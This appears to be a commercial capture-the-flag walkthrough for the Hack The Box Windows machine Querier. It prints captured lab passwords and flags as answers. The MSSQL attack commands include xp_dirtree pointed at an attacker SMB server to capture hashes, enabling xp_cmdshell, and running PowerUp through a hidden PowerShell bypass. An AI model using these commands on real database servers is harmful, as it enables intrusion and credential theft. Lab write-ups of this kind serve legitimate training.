# ⚡ SecLabs Playbook: Querier

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Querier** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Querier` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** What non-administrative share is available on Querier over SMB?

* **Observed Evidence / Output:** reports

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What is the password for the reporting user on the Querier database?

* **Observed Evidence / Output:** PcwTWTHRwryjc$c6”

![step_04.png](./images/step_04.png)

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What user is the MSSQL server running as?

 

* **Observed Evidence / Output:** mssql-svc

```jsx
impacket-mssqlclient -windows-auth 'QUERIER/reporting:PcwTWTHRwryjc$c6'@10.10.10.125 -port 1433 -db volume
EXEC master..xp_dirtree '\\10.10.14.8\share';
impacket-smbserver -smb2support shared $(pwd)

```

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What is the mssql-svc user's password?

* **Observed Evidence / Output:** corporate568

![step_07.png](./images/step_07.png)

**Is the mssql-svc a server admin on Querier's MSSQL instance?**

* **Observed Evidence / Output:** yes

![step_08.png](./images/step_08.png)

![step_09.png](./images/step_09.png)

```jsx
EXECUTE sp_configure 'show advanced options', 1
RECONFIGURE
EXECUTE sp_configure 'xp_cmdshell', 1
RECONFIGURE
```

**Submit the flag located on the mssql-svc user's desktop.**

* **Observed Evidence / Output:** a156b32e6a225cc9c25f5c34211410c3

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** What is the full path of the Group Policy Preference file on Querier?

* **Observed Evidence / Output:** C:\ProgramData\Microsoft\Group Policy\History\{31B2F340-016D-11D2-945F-00C04FB984F9}\Machine\Preferences\Groups\Groups.xml

```jsx
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;          RECONFIGURE;
EXEC xp_cmdshell 'powershell -NoP -W Hidden -EP Bypass -Command ". ''C:\Users\mssql-svc\Desktop\PowerUp.ps1''; Invoke-AllChecks -Verbose | Tee-Object C:\Users\mssql-svc\Desktop\powerup.txt"';
 EXEC xp_cmdshell 'dir /b "C:\ProgramData\Microsoft\Group Policy\History\{31B2F340-016D-11D2-945F-00C04FB984F9}\Machine\Preferences\Groups\Groups.xml"';

```

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** What is the administrator user's password?

* **Observed Evidence / Output:** MyUnclesAreMarioAndLuigi!!1!

**Submit the flag located on the administrator user's desktop.**

* **Observed Evidence / Output:** e58217783e0bfc2049fa8d30ccbb27a1

![step_12.png](./images/step_12.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
